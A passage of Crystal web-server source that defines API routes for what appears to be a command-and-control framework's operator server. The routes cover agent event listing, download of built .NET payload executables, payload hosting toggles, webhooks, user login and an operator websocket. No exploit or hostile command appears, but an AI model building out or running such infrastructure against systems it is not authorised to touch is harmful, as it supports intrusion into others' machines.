      next error(env, 404, "dotnet bytes not found") unless bytes

      # The stored name is free-form (webhook precedent); only the
      # Content-Disposition value needs the payload-name charset.
      filename = sanitize_payload_name(dotnet.name, "dotnet-#{dotnet.id}.exe")
      env.response.content_type = "application/octet-stream"
      env.response.headers["Content-Disposition"] =
        %{attachment; filename="#{filename}"}
      env.response.write(bytes)
    end

    delete "/api/v1/dotnets/:id" do |env|
      api_write(env, Halite.delete_dotnet(env.params.url["id"].to_i64?))
    end

    get "/api/v1/events" do |env|
      api_write(env, Halite.list_events(
        env.params.query["agent_id"]?,
        query_int(env, "limit", 100),
      ))
    end

    # ------------------------------------------------------------ auth/users

    # Public (see AuthHandler): exchanges username/password for the
    # account's API key. The key then authenticates every other /api/v1
    # call (Bearer header or ?token= query fallback).
    post "/api/v1/auth/login" do |env|
      body = parse_json_body(env)
      unless body
        next error(env, 400, "invalid JSON body")
      end
      username = body["username"]?.try &.as_s?
      password = body["password"]?.try &.as_s?
      if username && password
        if (user = settings.authenticate(username, password))
          # Server-side audit event: shown live in operator Event Logs.
          record_login_event("user_login", user.username, client_ip(env))
          json(env) do |b|
            b.object do
              b.field "username", user.username
              b.field "api_key", user.api_key
            end
          end
        else
          record_login_event("user_login_failed", username, client_ip(env))
          error(env, 401, "invalid username or password")
        end
      else
        error(env, 400, "username and password are required")
      end
    end

    # Settings users-section management (operator-authenticated). The
    # create response is the only place a user's API key is ever exposed.
    get "/api/v1/settings/users" do |env|
      api_write(env, Halite.list_users)
    end

    post "/api/v1/settings/users" do |env|
      body = parse_json_body(env)
      next error(env, 400, "invalid JSON body") unless body
      api_write(env, Halite.add_user(body))
    end

    delete "/api/v1/settings/users/:username" do |env|
      api_write(env, Halite.delete_user(env.params.url["username"]))
    end

    # ------------------------------------------------------------- hosting

    # Payload hosting (docs/protocol.md "Payload hosting"): the second
    # HTTP surface that serves built payloads by id, toggled here. Both
    # responses carry the live socket state (listening / bind_error)
    # alongside the persisted settings.
    get "/api/v1/settings/hosting" do |env|
      api_write(env, Halite.get_hosting)
    end

    patch "/api/v1/settings/hosting" do |env|
      body = parse_json_body(env)
      next error(env, 400, "invalid JSON body") unless body
      api_write(env, Halite.update_hosting(body))
    end

    # ------------------------------------------------------------- webhooks

    # Discord-style event POSTs (docs/protocol.md "Webhooks"). The webhooks
    # table is managed here and (as the authoritative source) by the
    # config file's webhooks: section; delivery itself runs on the
    # WebhookDispatcher fiber, never on these request paths.
    get "/api/v1/settings/webhooks" do |env|
      api_write(env, Halite.list_webhooks)
    end

    post "/api/v1/settings/webhooks" do |env|
      body = parse_json_body(env)
      next error(env, 400, "invalid JSON body") unless body
      api_write(env, Halite.create_webhook(body))
    end

    patch "/api/v1/settings/webhooks/:id" do |env|
      body = parse_json_body(env)
      next error(env, 400, "invalid JSON body") unless body
      api_write(env, Halite.update_webhook(env.params.url["id"].to_i64?, body))
    end

    delete "/api/v1/settings/webhooks/:id" do |env|
      api_write(env, Halite.delete_webhook(env.params.url["id"].to_i64?))
    end

    # Delivers one sample payload synchronously (ignores the enabled flag
    # and the events filter — an explicit operator request).
    post "/api/v1/settings/webhooks/:id/test" do |env|
      # Drain an (optional) request body first: an unread body makes the
      # server close the connection, killing keep-alive.
      parse_json_body(env)
      api_write(env, Halite.test_webhook(env.params.url["id"].to_i64?))
    end
  end

  # -------------------------------------------------------------- websocket

  private def self.register_ws_routes
    # Auth is enforced by AuthHandler (Bearer header or ?token= query).
    ws "/api/v1/ws" do |socket, _env|
      hub.add(socket)
      socket.on_close do
        hub.remove(socket)
      end
      socket.on_message do |_message|
        # Client-to-server messages are unused in v1.
      end
    end
  end
end
